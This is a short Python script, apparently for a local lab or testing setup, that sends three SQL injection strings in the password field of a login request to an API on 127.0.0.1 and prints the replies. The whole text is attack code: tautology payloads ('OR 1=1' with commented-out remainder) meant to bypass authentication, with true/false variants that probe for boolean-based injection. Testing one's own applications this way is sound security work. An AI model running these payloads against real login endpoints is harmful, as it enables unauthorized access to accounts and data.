payloads = [
    {'username': 'admin', 'password': "' OR '1'='1 -- 
"},
    {'username': 'admin', 'password': "' OR '1'='1 AND '1'='1 -- 
"},
    {'username': 'admin', 'password': "' OR '1'='1 AND '1'='2 -- 
"}
]
for payload in payloads:
    response = requests.post('http://127.0.0.1:4000/api/login', json=payload)
    print(response.json())
